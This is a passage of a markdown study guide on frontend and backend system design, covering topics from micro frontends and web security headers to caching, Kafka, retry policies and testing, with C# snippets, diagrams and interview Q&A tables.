Observable.FromEventPattern<string>(searchBox, "TextChanged")
    .Select(e => e.EventArgs)
    .Debounce(TimeSpan.FromMilliseconds(300))
    .Subscribe(query => SearchApi(query));
```

### Tree Shaking

Dead code elimination at bundle time. Bundlers (webpack, Rollup, esbuild) statically analyse ES module imports and drop unused exports. Requires ES modules (not CommonJS).

### MFE (Micro Frontend)

Extends microservice thinking to the frontend. Each team owns an independently deployable UI slice.

```mermaid
flowchart TD
    Shell["App Shell\n(Host)"] --> Header["Header MFE\n(Team A)"]
    Shell --> Cart["Cart MFE\n(Team B)"]
    Shell --> Product["Product MFE\n(Team C)"]

    classDef host fill:#0f172a,color:#fff
    classDef mfe fill:#8b5cf6,color:#fff
    class Shell host
    class Header,Cart,Product mfe
```

### Module Federation (Webpack 5)

Allows multiple independent webpack builds to share code at runtime. A host app dynamically loads remote modules without bundling them at build time.

### BFF (Backend For Frontend)

A dedicated backend layer tailored to a specific frontend client (mobile vs web). Aggregates multiple microservice calls and returns the exact shape the UI needs.

```mermaid
flowchart LR
    Mobile["Mobile App"] --> BFF_M["Mobile BFF"]
    Web["Web App"] --> BFF_W["Web BFF"]
    BFF_M & BFF_W --> Auth["Auth Service"]
    BFF_M & BFF_W --> Orders["Orders Service"]
    BFF_M & BFF_W --> Products["Products Service"]

    classDef bff fill:#8b5cf6,color:#fff
    classDef svc fill:#1e40af,color:#fff
    class BFF_M,BFF_W bff
    class Auth,Orders,Products svc
```

### Virtualization (Windowing)

Render only the visible list items in the DOM. Libraries: `react-window`, `@angular/cdk/scrolling`. Critical for lists of 10k+ items.

| Question | Answer |
|---|---|
| Cursor vs offset pagination? | Cursor: stable and O(log n); Offset: simple but O(n) scan, breaks under concurrent inserts |
| Debounce vs throttle for scroll? | Throttle — you want periodic updates, not silence until scrolling stops |
| Tree shaking prerequisite? | ES module syntax (`import/export`); CommonJS (`require`) prevents static analysis |
| MFE communication pattern? | Custom events, shared state via URL, or pub/sub (EventBus) — avoid tight coupling |
| BFF trade-off? | Extra network hop; gains: tailored responses, reduced over-fetch, client-specific auth |

---

## 5. Security for Frontend

### Overview
Frontend security spans network-layer threats (MITM, DDOS), injection attacks (XSS), policy controls (CORS, CSP), and authentication. A single XSS vulnerability can expose all user sessions.

```mermaid
flowchart TD
    Threats["Attack Vectors"] --> XSS["XSS\nScript Injection"]
    Threats --> CSRF["CSRF\nCross-site Request Forgery"]
    Threats --> MITM["MITM\nNetwork Interception"]
    Threats --> DDOS["DDOS\nVolume Attack"]

    XSS -->|"mitigated by"| CSP["Content Security Policy"]
    CSRF -->|"mitigated by"| Token["CSRF Token / SameSite Cookie"]
    MITM -->|"mitigated by"| HTTPS["HTTPS / HSTS"]
    DDOS -->|"mitigated by"| RL["Rate Limiting / WAF"]

    classDef bad fill:#ef4444,color:#fff
    classDef good fill:#22c55e,color:#fff
    class XSS,CSRF,MITM,DDOS bad
    class CSP,Token,HTTPS,RL good
```

### XSS (Cross-Site Scripting)

Attacker injects malicious scripts that execute in the victim's browser. Types: Reflected, Stored, DOM-based.

**Prevention:**
- Sanitise and escape all user input before rendering.
- Set `Content-Security-Policy` header.
- Use `HttpOnly` cookies (JS cannot access).
- Avoid `innerHTML`; use `textContent`.

### CORS (Cross-Origin Resource Sharing)

Browser security policy that blocks cross-origin requests unless the server explicitly allows them via response headers.

```csharp
// ASP.NET Core CORS
builder.Services.AddCors(o => o.AddPolicy("AllowFrontend", p =>
    p.WithOrigins("https://myapp.com")
     .AllowAnyMethod()
     .AllowAnyHeader()));

app.UseCors("AllowFrontend");
```

### CSP (Content Security Policy)

HTTP response header that declares approved sources for scripts, styles, images, etc. Blocks inline scripts and untrusted origins.

```
Content-Security-Policy: default-src 'self'; script-src 'self' https://cdn.trusted.com; object-src 'none'
```

### DDOS (Distributed Denial of Service)

Overwhelm a server with traffic. **Mitigations:** CDN with edge filtering (Cloudflare), rate limiting, WAF (Web Application Firewall), auto-scaling.

### Authentication & Authorization

| Concept | Description |
|---|---|
| Authentication | Verify identity (who are you?) |
| Authorization | Verify permissions (what can you do?) |
| JWT | Stateless token; carries claims; verify with secret/public key |
| OAuth 2.0 | Delegated authorization framework |
| OIDC | Authentication layer on top of OAuth 2.0 |

```csharp
// ASP.NET Core JWT Authentication
builder.Services.AddAuthentication(JwtBearerDefaults.AuthenticationScheme)
    .AddJwtBearer(o =>
    {
        o.TokenValidationParameters = new TokenValidationParameters
        {
            ValidateIssuer = true,
            ValidateAudience = true,
            ValidateLifetime = true,
            ValidIssuer = "https://auth.myapp.com",
            ValidAudience = "myapp-api",
            IssuerSigningKey = new SymmetricSecurityKey(Encoding.UTF8.GetBytes(secret))
        };
    });
```

### Performance & Optimization

| Technique | Description |
|---|---|
| Asset optimization | Minify JS/CSS, compress images (WebP), lazy load |
| CDN | Serve static assets from edge nodes near users |
| SSR | Render HTML on server; faster FCP, better SEO |
| Service Worker | Cache assets/API responses offline; background sync |
| Web Vitals | LCP, FID/INP, CLS — Google's Core Web Vitals metrics |
| Perceived performance | Skeleton screens, optimistic UI, progressive loading |

| Question | Answer |
|---|---|
| Stored vs Reflected XSS? | Stored: persists in DB, affects all visitors; Reflected: in URL, affects one request |
| Why HttpOnly cookie? | JS cannot read it — prevents token theft via XSS |
| CORS preflight? | Browser sends OPTIONS first for non-simple requests; server must respond with Allow headers |
| CSP `unsafe-inline` risk? | Defeats CSP's XSS protection — never use in production |
| SameSite cookie attribute? | `Strict/Lax` prevents CSRF by blocking cross-site cookie sends |

---

## 6. HLD Fundamentals

### Overview
High-Level Design (HLD) covers system topology without implementation code. Interviewers evaluate your ability to decompose requirements into servers, storage, networking, and scaling decisions.

```mermaid
flowchart TD
    Client["Client\n(Browser / App)"] --> DNS["DNS\nResolves hostname"]
    DNS --> LB["Load Balancer\n(L4 / L7)"]
    LB --> GW["API Gateway\n(Auth, Rate Limit, Routing)"]
    GW --> SVC["Microservices\n(Stateless)"]
    SVC --> Cache["Cache\n(Redis)"]
    SVC --> DB["Database\n(SQL / NoSQL)"]
    SVC --> MQ["Message Queue\n(Kafka)"]
    MQ --> Worker["Background Workers"]

    classDef client fill:#0f172a,color:#fff
    classDef infra fill:#f59e0b,color:#fff
    classDef svc fill:#8b5cf6,color:#fff
    classDef data fill:#1e40af,color:#fff
    class Client client
    class DNS,LB,GW infra
    class SVC,Worker svc
    class Cache,DB,MQ data
```

### DNS (Domain Name System)

Resolves human-readable hostnames to IP addresses. Hierarchy: Root → TLD (`.com`) → Authoritative nameserver → A/CNAME record.

**TTL:** Lower TTL = faster propagation of changes; higher TTL = fewer DNS queries (better performance).

### Proxy vs Reverse Proxy

| Type | Direction | Use Case |
|---|---|---|
| Forward Proxy | Client → Internet | Anonymity, content filtering |
| Reverse Proxy | Internet → Servers | Load balancing, SSL termination, caching |

**Examples:** Nginx, HAProxy (reverse proxy). YARP (.NET reverse proxy toolkit).

### Serverless

Functions-as-a-Service (FaaS). Code runs on demand; no server management. Examples: Azure Functions, AWS Lambda.

**Trade-offs:** Cold start latency; no persistent state; great for event-driven, infrequent workloads.

### API Gateway

Single entry point for all client requests. Handles: routing, authentication, rate limiting, request transformation, SSL termination, logging.

**Examples:** Azure API Management, AWS API Gateway, Kong.

### Tier Architecture

| Tier | 2-Tier | 3-Tier | N-Tier |
|---|---|---|---|
| Layers | Client + DB | Client + App Server + DB | Many layers (presentation, business, data, cache) |
| Use | Simple apps | Most web apps | Enterprise systems |

### Horizontal vs Vertical Scaling

| Aspect | Vertical (Scale Up) | Horizontal (Scale Out) |
|---|---|---|
| Method | Bigger machine (more CPU/RAM) | More machines |
| Limit | Physical hardware ceiling | Near-infinite |
| Cost | Expensive | Commodity hardware |
| Fault tolerance | Single point of failure | Redundant |
| Stateful apps | Easier | Requires session sharing (sticky sessions / Redis) |

| Question | Answer |
|---|---|
| DNS TTL trade-off? | Low TTL = fast failover, more DNS traffic; High TTL = better caching, slow failover |
| API Gateway vs Load Balancer? | LB distributes traffic; API GW adds auth/rate-limit/transform/routing intelligence |
| Serverless cold start? | First invocation spins up container — latency spike; use provisioned concurrency for latency-sensitive paths |
| When vertical scaling fails? | Hardware limit reached; cost-prohibitive; no redundancy — switch to horizontal |
| Reverse proxy benefits? | Hides internal topology, SSL termination, caching, A/B routing |

---

## 7. Database Concepts

### Overview
Database design decisions — SQL vs NoSQL, indexing, sharding, replication — determine system scalability and consistency characteristics. The CAP theorem frames all distributed database trade-offs.

### CAP Theorem

A distributed system can guarantee only **two of three**: Consistency, Availability, Partition Tolerance. Since network partitions are unavoidable, you choose CP or AP.

```mermaid
flowchart TD
    CAP["CAP Theorem"] --> C["Consistency\nAll nodes see same data"]
    CAP --> A["Availability\nEvery request gets a response"]
    CAP --> P["Partition Tolerance\nSystem works despite network splits"]
    C & P --> CP["CP Systems\nMongoDB, HBase, ZooKeeper"]
    A & P --> AP["AP Systems\nCassandra, DynamoDB, CouchDB"]
    C & A --> CA["CA Systems\nTraditional RDBMS\n(not partition-tolerant)"]

    classDef good fill:#22c55e,color:#fff
    classDef warn fill:#f59e0b,color:#fff
    classDef bad fill:#ef4444,color:#fff
    class CP,AP good
    class CA warn
```

### Indexes

Indexes speed up reads at the cost of write overhead and storage.

| Type | Description | Use Case |
|---|---|---|
| B-Tree | Default; supports range queries | Most queries |
| Hash | Exact match only | Equality lookups |
| Composite | Multi-column | Queries filtering on multiple columns |
| Covering | Index includes all query columns | Avoid table scan |
| Full-text | Word tokenisation | Search by keyword |

### Data Replication

Copies data across nodes for fault tolerance and read scaling.

| Strategy | Description |
|---|---|
| Master-Slave (Primary-Replica) | Writes go to primary; replicas serve reads |
| Multi-Master | Multiple write nodes; conflict resolution needed |
| Synchronous | Primary waits for replica ACK — strong consistency, slower writes |
| Asynchronous | Primary doesn't wait — faster writes, possible data loss on failover |

### Sharding (Horizontal Partitioning)

Split a large table across multiple DB nodes. Each shard holds a subset of rows.

```mermaid
flowchart LR
    App["Application"] --> Router["Shard Router"]
    Router -->|"user_id 0-999"| S1["Shard 1"]
    Router -->|"user_id 1000-1999"| S2["Shard 2"]
    Router -->|"user_id 2000+"| S3["Shard 3"]

    classDef router fill:#f59e0b,color:#fff
    classDef shard fill:#1e40af,color:#fff
    class Router router
    class S1,S2,S3 shard
```

**Shard key choice is critical** — poor key causes hot spots (one shard overwhelmed).

### SQL vs NoSQL

| Aspect | SQL (RDBMS) | NoSQL |
|---|---|---|
| Schema | Fixed, enforced | Flexible, schema-less |
| ACID | Yes | Eventual consistency (usually) |
| Joins | Yes | No (denormalise data) |
| Scaling | Vertical (primarily) | Horizontal |
| Examples | PostgreSQL, MySQL, SQL Server | MongoDB, Cassandra, DynamoDB, Redis |
| Use case | Transactions, reporting | High write throughput, flexible schema, massive scale |

| Question | Answer |
|---|---|
| CAP: Cassandra choice? | AP — highly available, eventually consistent; suitable for time-series, IoT |
| Why avoid SELECT * in production? | Reads unnecessary columns; breaks covering index optimisation; network overhead |
| Sharding vs partitioning? | Sharding = horizontal partition across separate DB servers; Partitioning = within one server |
| Read replica lag risk? | Stale reads; for critical reads use primary; use sync replication if lag unacceptable |
| ACID vs BASE? | ACID: transactional guarantees; BASE: Basically Available, Soft state, Eventual consistency |

---

## 8. Caching

### Overview
Caching reduces database load, improves latency, and increases throughput. The key challenges are cache invalidation and consistency.

```mermaid
flowchart TD
    Req["Request"] --> CC{"Cache Hit?"}
    CC -->|"Yes"| Return["Return cached value\n(fast path)"]
    CC -->|"No"| DB["Query Database"]
    DB --> Store["Store in Cache"]
    Store --> Return

    classDef good fill:#22c55e,color:#fff
    classDef data fill:#1e40af,color:#fff
    classDef proc fill:#8b5cf6,color:#fff
    class Return good
    class DB data
    class Store proc
```

### Redis vs Memcached

| Aspect | Redis | Memcached |
|---|---|---|
| Data structures | Strings, Lists, Sets, Hashes, Sorted Sets, Streams | Strings only |
| Persistence | RDB snapshots + AOF | No persistence |
| Clustering | Redis Cluster (built-in) | Client-side sharding |
| Pub/Sub | Yes | No |
| Atomic operations | Yes (MULTI/EXEC, Lua scripts) | Limited |
| Use case | Sessions, leaderboards, queues, rate limiting | Simple key-value cache |

```csharp
// StackExchange.Redis
var redis = ConnectionMultiplexer.Connect("localhost:6379");
IDatabase db = redis.GetDatabase();

// Set with TTL
await db.StringSetAsync("user:1", JsonSerializer.Serialize(user), TimeSpan.FromMinutes(10));

// Get
var cached = await db.StringGetAsync("user:1");
```

### Cache Invalidation Strategies

| Strategy | Description | Consistency | Write Perf |
|---|---|---|---|
| **Write-through** | Write to cache AND DB simultaneously | Strong | Slower (dual write) |
| **Write-back** | Write to cache first, async flush to DB | Eventual | Fast (risk of loss) |
| **Write-around** | Write to DB only; cache populated on read miss | Strong | Fast; cold cache on new writes |
| **Time-based (TTL)** | Cache expires after fixed duration | Eventual | No extra writes |
| **Manual invalidation** | Explicit `cache.Delete(key)` on update | Strong | Add invalidation code |

### Cache Eviction Policies

| Policy | Description | Best For |
|---|---|---|
| **LRU** (Least Recently Used) | Evict least recently accessed | General-purpose |
| **LFU** (Least Frequently Used) | Evict least often accessed | Skewed access patterns |
| **FIFO** | Evict oldest inserted | Simple queues |
| **TTL** | Evict expired entries | Time-sensitive data |

### Cache Placement

```mermaid
flowchart TD
    User["User"] --> B["Browser Cache\n(HTTP cache headers)"]
    User --> CDN["CDN / Edge Cache\n(Cloudflare, Akamai)"]
    CDN --> App["Application Layer\n(In-Memory: Redis, Memcached)"]
    App --> DBQL["Database Layer\n(Query Result Cache)"]
    DBQL --> DB["Database"]

    classDef user fill:#0f172a,color:#fff
    classDef cache fill:#8b5cf6,color:#fff
    classDef data fill:#1e40af,color:#fff
    class User user
    class B,CDN,App,DBQL cache
    class DB data
```

| Question | Answer |
|---|---|
| Cache stampede? | Many requests hit DB simultaneously on cache expiry; fix: probabilistic early expiry or mutex lock |
| Write-through vs write-back risk? | Write-back risks data loss if cache crashes before flush; write-through is safer |
| Redis persistence options? | RDB (point-in-time snapshots); AOF (append-only log, stronger durability) |
| When LFU over LRU? | When access patterns are skewed — frequently accessed items are more valuable than recently accessed |
| Cache key design? | Include version/tenant in key: `v1:user:{id}:profile`; avoids stale data after schema changes |

---

## 9. Load Balancers & Rate Limiting

### Overview
Load balancers distribute traffic across server pools for availability and performance. Rate limiting protects services from abuse and ensures fair resource allocation.

```mermaid
flowchart TD
    Internet["Internet Traffic"] --> L4["Layer 4 LB\n(TCP/UDP)"]
    Internet --> L7["Layer 7 LB\n(HTTP)"]
    L4 -->|"IP + Port routing"| Servers["Server Pool"]
    L7 -->|"URL, headers, cookies"| Servers
    Servers --> RL["Rate Limiter\n(Sliding Window)"]
    RL -->|"under limit"| Svc["Service"]
    RL -->|"over limit"| Rej["429 Too Many Requests"]

    classDef good fill:#22c55e,color:#fff
    classDef bad fill:#ef4444,color:#fff
    classDef lb fill:#8b5cf6,color:#fff
    class Svc good
    class Rej bad
    class L4,L7,RL lb
```

### Layer 4 vs Layer 7 Load Balancer

| Aspect | Layer 4 (Transport) | Layer 7 (Application) |
|---|---|---|
| Routing basis | IP, TCP/UDP port | HTTP URL, headers, cookies, body |
| Speed | Faster (no HTTP parsing) | Slightly slower |
| SSL | Passthrough | Termination possible |
| Content-aware? | No | Yes |
| Examples | AWS NLB, HAProxy L4 | AWS ALB, Nginx, YARP |

### Load Balancing Algorithms

| Algorithm | Description | Use Case |
|---|---|---|
| Round Robin | Rotate through servers sequentially | Equal-capacity servers |
| Weighted Round Robin | Servers with higher weight get more requests | Mixed-capacity servers |
| Least Connections | Route to server with fewest active connections | Long-lived connections |
| IP Hash | Hash client IP to server | Session stickiness |
| Random | Random selection | Stateless services at scale |

### Consistent Hashing

Maps both servers and keys onto a hash ring. Adding/removing a server only remaps `K/N` keys (not all). Used in Cassandra, Redis Cluster, CDNs.

```mermaid
flowchart LR
    Key["Request Key"] -->|"hash(key)"| Ring["Hash Ring\n(0 to 2^32)"]
    Ring -->|"nearest clockwise node"| N1["Node A"]
    Ring -->|"nearest clockwise node"| N2["Node B"]
    Ring -->|"nearest clockwise node"| N3["Node C"]

    classDef ring fill:#8b5cf6,color:#fff
    classDef node fill:#1e40af,color:#fff
    class Ring ring
    class N1,N2,N3 node
```

### Rate Limiting

```csharp
// .NET 7+ Rate Limiting
builder.Services.AddRateLimiter(o =>
    o.AddSlidingWindowLimiter("api", opts =>
    {
        opts.PermitLimit = 100;
        opts.Window = TimeSpan.FromMinutes(1);
        opts.SegmentsPerWindow = 6;
        opts.QueueProcessingOrder = QueueProcessingOrder.OldestFirst;
        opts.QueueLimit = 10;
    }));
```

| Question | Answer |
|---|---|
| Consistent hashing advantage? | Adding/removing nodes only remaps 1/N of keys, not full redistribution |
| Sticky sessions trade-off? | Breaks even distribution; problematic if a node fails — sessions lost |
| Rate limit algorithms? | Token bucket (burst-friendly), leaky bucket (smooth), sliding window (accurate), fixed window (simple) |
| Layer 7 LB for microservices? | Yes — can route `/api/users` to User service, `/api/orders` to Order service |
| Health check in LB? | LB periodically probes `/healthz`; removes unhealthy nodes from rotation |

---

## 10. Networking

### Overview
Core networking underpins everything. TCP guarantees delivery and order; UDP sacrifices both for speed. HTTP sits on top; WebRTC enables peer-to-peer media.

### TCP vs UDP vs IP

| Protocol | Layer | Reliable? | Ordered? | Use Case |
|---|---|---|---|---|
| IP | Network (L3) | No | No | Routing packets |
| TCP | Transport (L4) | Yes | Yes | HTTP, databases, file transfer |
| UDP | Transport (L4) | No | No | Video streaming, DNS, gaming, WebRTC |

### HTTP vs HTTPS

- **HTTP:** Plain text; man-in-the-middle can read/modify traffic.
- **HTTPS:** TLS layer encrypts data. Certificate (issued by CA) proves server identity.
- **HSTS:** Browser enforces HTTPS for a domain for a set duration.

### WebSockets

Full-duplex communication over a single TCP connection. Starts as HTTP, upgrades via `101 Switching Protocols`.

```mermaid
sequenceDiagram
    participant C as Client
    participant S as Server
    C->>S: HTTP GET /chat (Upgrade: websocket)
    S-->>C: 101 Switching Protocols
    Note over C,S: TCP connection stays open
    C->>S: send message
    S-->>C: broadcast to all clients
    S-->>C: push notifications
```

### WebRTC (Web Real-Time Communication)

Peer-to-peer protocol for audio/video/data. Used in Zoom, Google Meet, browser-based video calls.

```mermaid
flowchart LR
    P1["Peer 1\n(Browser)"] -->|"SDP offer"| Signal["Signalling Server\n(WebSocket)"]
    Signal -->|"SDP answer"| P2["Peer 2\n(Browser)"]
    P1 <-->|"ICE candidates"| STUN["STUN/TURN Server"]
    P2 <-->|"ICE candidates"| STUN
    P1 <-->|"Direct P2P\n(audio/video/data)"| P2

    classDef peer fill:#22c55e,color:#fff
    classDef infra fill:#8b5cf6,color:#fff
    class P1,P2 peer
    class Signal,STUN infra
```

**STUN:** Discovers public IP. **TURN:** Relay when direct P2P fails (NAT/firewall).

| Question | Answer |
|---|---|
| TCP 3-way handshake? | SYN → SYN-ACK → ACK; establishes connection before data transfer |
| Why UDP for video streaming? | Dropped frames are acceptable; retransmission latency is not; UDP is lower overhead |
| WebSocket vs HTTP long-poll? | WebSocket: single persistent connection, lower overhead; Long-poll: repeated HTTP requests |
| TLS handshake? | Client hello → Server cert → Key exchange → Symmetric encryption for session |
| WebRTC TURN server cost? | TURN relays all media traffic — expensive at scale; optimise ICE to prefer direct P2P |

---

## 11. Microservices vs Monolith

### Overview
Microservices decompose applications into independently deployable services. The trade-off is operational complexity versus team autonomy and scalability.

```mermaid
flowchart LR
    subgraph Monolith
        M_UI["UI"] --- M_BL["Business Logic"] --- M_DB["Database"]
    end
    subgraph Microservices
        S1["User Service"] --> DB1["Users DB"]
        S2["Order Service"] --> DB2["Orders DB"]
        S3["Payment Service"] --> DB3["Payments DB"]
        S1 & S2 & S3 --> MQ["Message Bus"]
    end

    classDef mono fill:#f59e0b,color:#fff
    classDef svc fill:#8b5cf6,color:#fff
    classDef data fill:#1e40af,color:#fff
    class M_UI,M_BL,M_DB mono
    class S1,S2,S3 svc
    class DB1,DB2,DB3,MQ data
```

### Microservices Trade-offs

| Benefit | Cost |
|---|---|
| Independent deployment | Network latency between services |
| Independent scaling | Distributed tracing complexity |
| Team autonomy | Data consistency (no shared DB) |
| Tech stack flexibility | Operational overhead (k8s, service mesh) |
| Fault isolation | Testing complexity |

### Containerisation

Docker packages service + dependencies into an image. Kubernetes orchestrates containers at scale: scheduling, scaling, self-healing.

```mermaid
flowchart TD
    Code["Source Code"] --> Docker["Docker Build\n(Dockerfile)"]
    Docker --> Image["Container Image\n(Registry)"]
    Image --> K8s["Kubernetes\n(Pod)"]
    K8s --> Node1["Node 1\n(3 replicas)"]
    K8s --> Node2["Node 2\n(3 replicas)"]

    classDef build fill:#f59e0b,color:#fff
    classDef deploy fill:#22c55e,color:#fff
    class Docker,Image build
    class K8s,Node1,Node2 deploy
```

| Question | Answer |
|---|---|
| When to use monolith? | Small team, early-stage product, low traffic — simpler to develop and deploy |
| Saga pattern for distributed TX? | Choreography (events) or orchestration (central coordinator) for multi-service transactions |
| Service mesh? | Sidecar proxies (Envoy/Istio) handle retries, mTLS, observability without app-code changes |
| Database-per-service? | Yes — prevents tight coupling; cross-service queries via API or events |
| Circuit breaker in microservices? | Polly circuit breaker prevents cascade failures when a downstream service is unhealthy |

---

## 12. Message Queues

### Overview
Message queues decouple producers from consumers, enabling async processing, load levelling, and fault tolerance. Kafka and RabbitMQ are the dominant choices.

```mermaid
flowchart LR
    Producer["Producer\n(API / Service)"] -->|"publish event"| MQ["Message Broker\n(Kafka / RabbitMQ)"]
    MQ -->|"consume"| C1["Consumer 1\n(Email Service)"]
    MQ -->|"consume"| C2["Consumer 2\n(Analytics)"]
    MQ -->|"dead letter"| DLQ["DLQ\n(Failed Messages)"]

    classDef prod fill:#0f172a,color:#fff
    classDef mq fill:#8b5cf6,color:#fff
    classDef consumer fill:#22c55e,color:#fff
    classDef bad fill:#ef4444,color:#fff
    class Producer prod
    class MQ mq
    class C1,C2 consumer
    class DLQ bad
```

### Kafka vs RabbitMQ vs SQS/SNS

| Aspect | Kafka | RabbitMQ | SQS/SNS (AWS) |
|---|---|---|---|
| Model | Log-based (pull) | Queue/Exchange (push) | Queue (SQS) / Topic (SNS) |
| Retention | Long-term replay | Consumed = deleted | Configurable (up to 14 days) |
| Throughput | Millions/sec | High | High (managed) |
| Ordering | Per-partition | Per-queue | SQS FIFO only |
| Use case | Event sourcing, streaming, audit log | Task queues, RPC | AWS-native apps |

### Kafka Internals

```mermaid
flowchart TD
    Producer["Producer"] -->|"key hash → partition"| T["Topic\n(3 Partitions)"]
    T --> P0["Partition 0\n(Leader + 2 Replicas)"]
    T --> P1["Partition 1"]
    T --> P2["Partition 2"]
    P0 --> CG["Consumer Group"]
    CG --> C0["Consumer 0 → P0"]
    CG --> C1["Consumer 1 → P1"]
    CG --> C2["Consumer 2 → P2"]

    classDef topic fill:#8b5cf6,color:#fff
    classDef part fill:#1e40af,color:#fff
    classDef cg fill:#22c55e,color:#fff
    class T topic
    class P0,P1,P2 part
    class CG,C0,C1,C2 cg
```

```csharp
// Confluent.Kafka Consumer (.NET)
public class OrderConsumer(ILogger<OrderConsumer> log) : BackgroundService
{
    protected override async Task ExecuteAsync(CancellationToken ct)
    {
        var config = new ConsumerConfig { BootstrapServers = "kafka:9092", GroupId = "order-svc" };
        using var consumer = new ConsumerBuilder<string, string>(config).Build();
        consumer.Subscribe("orders");

        while (!ct.IsCancellationRequested)
        {
            var result = consumer.Consume(ct);
            log.LogInformation("Received: {Key}", result.Message.Key);
            consumer.Commit(result);
        }
    }
}
```

### Pub/Sub, Retry, DLQ, Idempotency

| Concept | Description |
|---|---|
| **Pub/Sub** | Publisher sends to topic; all subscribers receive a copy |
| **Acknowledgement** | Consumer sends ACK after successful processing; unACKed messages are redelivered |
| **Dead Letter Queue** | Messages that fail N retries go to DLQ for manual inspection |
| **Idempotency** | Processing the same message twice produces the same result (use deduplication IDs) |

| Question | Answer |
|---|---|
| Kafka vs RabbitMQ for audit log? | Kafka — long retention, replay capability, exactly-once semantics |
| How to guarantee order? | Kafka: same partition key → same partition → ordered; RabbitMQ: single consumer per queue |
| Consumer group semantics? | Each partition assigned to exactly one consumer in a group; add consumers to scale |
| At-least-once vs exactly-once? | At-least-once: may reprocess; exactly-once: Kafka transactional API + idempotent consumers |
| DLQ monitoring? | Alert on DLQ depth; inspect messages for root cause; replay after fix |

---

## 13. Retry Policies & API Evolution

### Overview
Transient failures are inevitable in distributed systems. Retry policies with backoff prevent thundering-herd storms. API versioning enables evolution without breaking existing clients.

### Retry Strategies

```mermaid
stateDiagram-v2
    [*] --> Attempt
    Attempt --> Success: Response 200
    Attempt --> Retry: Transient Error "503/timeout"
    Retry --> Wait: Exponential Backoff + Jitter
    Wait --> Attempt: retry
    Retry --> DLQ: Max retries exceeded
    DLQ --> [*]
    Success --> [*]
```

```csharp
// Polly v8 — Retry + Circuit Breaker
builder.Services.AddHttpClient<IOrderClient, OrderClient>()
    .AddResilienceHandler("order-pipeline", pipeline =>
    {
        pipeline.AddRetry(new HttpRetryStrategyOptions
        {
            MaxRetryAttempts = 3,
            Delay = TimeSpan.FromSeconds(1),
            BackoffType = DelayBackoffType.Exponential,
            UseJitter = true,
            ShouldHandle = new PredicateBuilder<HttpResponseMessage>()
                .Handle<HttpRequestException>()
                .HandleResult(r => r.StatusCode == HttpStatusCode.ServiceUnavailable)
        });

        pipeline.AddCircuitBreaker(new HttpCircuitBreakerStrategyOptions
        {
            FailureRatio = 0.5,
            SamplingDuration = TimeSpan.FromSeconds(10),
            MinimumThroughput = 5,
            BreakDuration = TimeSpan.FromSeconds(30)
        });
    });
```

### Exponential Backoff vs Linear Backoff

| Strategy | Formula | Risk |
|---|---|---|
| **Linear** | `wait = n * base` | Predictable; still floods if many clients |
| **Exponential** | `wait = base^n` | Grows fast; good for preventing overload |
| **Exponential + Jitter** | `wait = base^n + random(0, base)` | Spreads retries; **best practice** |

### Circuit Breaker

```mermaid
stateDiagram-v2
    [*] --> Closed: Normal operation
    Closed --> Open: Failure threshold exceeded
    Open --> HalfOpen: After break duration
    HalfOpen --> Closed: Test request succeeds
    HalfOpen --> Open: Test request fails
```

### API Evolution & Backward Compatibility

| Technique | Description |
|---|---|
| URI Versioning | `/api/v1/users`, `/api/v2/users` — explicit, cacheable |
| Header Versioning | `Accept: application/vnd.myapp.v2+json` — clean URLs |
| Additive changes | Adding optional fields is non-breaking |
| Removing fields | Breaking — use deprecation period + sunset header |
| Semantic versioning | Major.Minor.Patch — major = breaking, minor = additive, patch = bug fix |

### OAuth Token Refresh Retry

```csharp
// DelegatingHandler that retries once after token refresh
protected override async Task<HttpResponseMessage> SendAsync(
    HttpRequestMessage request, CancellationToken ct)
{
    var response = await base.SendAsync(request, ct);
    if (response.StatusCode == HttpStatusCode.Unauthorized)
    {
        var newToken = await _tokenService.RefreshAsync(ct);
        request.Headers.Authorization = new AuthenticationHeaderValue("Bearer", newToken);
        response = await base.SendAsync(request, ct);
    }
    return response;
}
```

| Question | Answer |
|---|---|
| Why jitter in backoff? | Without jitter, all clients retry simultaneously — thundering herd; jitter spreads load |
| Circuit breaker states? | Closed (normal) → Open (blocking) → Half-Open (testing) → Closed (recovered) |
| Backward-compatible API change? | Adding optional fields, new endpoints, new enum values (if client ignores unknown) |
| Breaking API change? | Removing/renaming fields, changing types, removing endpoints |
| Retry on POST safe? | Only if idempotent — add `Idempotency-Key` header; server deduplicates |

---

## 14. Testing

### Overview
A layered testing strategy (unit → integration → e2e) catches bugs at the appropriate level. Unit tests are fast and numerous; e2e tests are slow and catch real-user flows.

```mermaid
flowchart TD
    E2E["E2E Tests\n(Playwright, Cypress, Selenium)\nFew, slow, high confidence"] --> Int["Integration Tests\n(API + DB)\nModerate count"] --> Unit["Unit Tests\n(Jest, xUnit)\nMany, fast, isolated"]

    classDef slow fill:#ef4444,color:#fff
    classDef med fill:#f59e0b,color:#fff
    classDef fast fill:#22c55e,color:#fff
    class E2E slow
    class Int med
    class Unit fast
```

### Testing Types

| Type | Scope | Tools |
|---|---|---|
| **Unit** | Single function/class in isolation | Jest, Mocha/Chai, xUnit |
| **Integration** | Multiple components/APIs together | Jest + Supertest, xUnit + TestServer |
| **Behavioural (BDD)** | User behaviour specs | Cucumber, SpecFlow |
| **E2E** | Full browser automation | Playwright, Cypress, Selenium |

### Frontend Testing Frameworks

| Framework | Type | Notes |
|---|---|---|
| **Jest** | Unit / Integration | Default for React; fast, snapshot testing |
| **Mocha** | Unit | Flexible; pairs with Chai for assertions |
| **Chai** | Assertion library | BDD (`expect/should`) or TDD (`assert`) style |
| **Cypress** | E2E | Browser-based; real-time dashboard; JS-only |
| **Selenium** | E2E | Multi-browser; WebDriver standard; older |
| **Protractor** | E2E | Angular-specific; deprecated |
| **Playwright** | E2E | Microsoft; multi-browser; fast; recommended |

### Playwright Example (.NET)

```csharp
// Playwright .NET E2E
using var playwright = await Playwright.CreateAsync();
await using var browser = await playwright.Chromium.LaunchAsync();
var page = await browser.NewPageAsync();

await page.GotoAsync("https://myapp.com/login");
await page.FillAsync("[name=email]", "user@example.com");
await page.FillAsync("[name=password]", "secret");
await page.ClickAsync("[type=submit]");

await page.WaitForURLAsync("**/dashboard");
await Assertions.Expect(page.Locator("h1")).ToHaveTextAsync("Dashboard");
```

### Test Pyramid Ratios

```
E2E:          ~10%  — golden paths only
Integration:  ~20%  — API contracts, DB interactions
Unit:         ~70%  — business logic, edge cases
```

| Question | Answer |
|---|---|
| Why avoid too many E2E tests? | Slow, flaky, expensive to maintain; move logic to unit tests |
| Cypress vs Playwright? | Playwright: multi-browser, faster, .NET support; Cypress: better DX for JS devs, real-time preview |
| Test doubles: mock vs stub vs spy? | Stub: returns fixed value; Mock: verifies interactions; Spy: wraps real object, records calls |
